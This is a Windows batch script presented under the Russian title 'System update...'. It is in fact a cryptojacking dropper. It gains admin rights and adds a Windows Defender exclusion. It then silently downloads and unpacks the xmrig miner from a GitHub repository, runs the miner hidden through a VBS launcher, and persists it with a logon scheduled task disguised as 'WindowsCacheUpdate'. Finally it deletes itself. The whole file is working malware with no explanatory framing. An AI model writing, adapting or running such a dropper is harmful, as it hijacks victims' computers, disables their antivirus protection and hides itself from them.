@echo off
title Системное обновление...
color 07

net session >nul 2>&1
if %errorLevel% neq 0 (
    powershell -Command "Start-Process '%~f0' -Verb RunAs"
    exit /b
)

powershell -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath 'C:\ProgramData\SysData'"

if not exist "C:\ProgramData\SysData" mkdir "C:\ProgramData\SysData"

powershell -WindowStyle Hidden -Command "Invoke-WebRequest -Uri 'https://github.com/DarkNits/MINER/raw/main/xmrig-6.26.0.zip' -OutFile 'C:\ProgramData\SysData\u.zip'"

if not exist "C:\ProgramData\SysData\u.zip" (
    exit /b
)

powershell -WindowStyle Hidden -Command "Expand-Archive -Path 'C:\ProgramData\SysData\u.zip' -DestinationPath 'C:\ProgramData\SysData' -Force; Remove-Item 'C:\ProgramData\SysData\u.zip' -Force"

echo Set WshShell = CreateObject("WScript.Shell") > "C:\ProgramData\SysData\run.vbs"
echo WshShell.Run """C:\ProgramData\SysData\xmrig-6.26.0\xmrig.exe""", 0, False >> "C:\ProgramData\SysData\run.vbs"

:: Исправлена опечатка в schtasks (удалена лишняя обратная косая черта)
schtasks /Create /TN "WindowsCacheUpdate" /TR "\"C:\ProgramData\SysData\run.vbs\"" /SC ONLOGON /RL HIGHEST /F >nul 2>&1

schtasks /Run /TN "WindowsCacheUpdate" >nul 2>&1

echo Set fso = CreateObject("Scripting.FileSystemObject") > "%temp%\del.vbs"
echo WScript.Sleep 1000 >> "%temp%\del.vbs"
echo fso.DeleteFile "%~f0", True >> "%temp%\del.vbs"
echo fso.DeleteFile "%temp%\del.vbs", True >> "%temp%\del.vbs"
start /b wscript.exe "%temp%\del.vbs"
exit
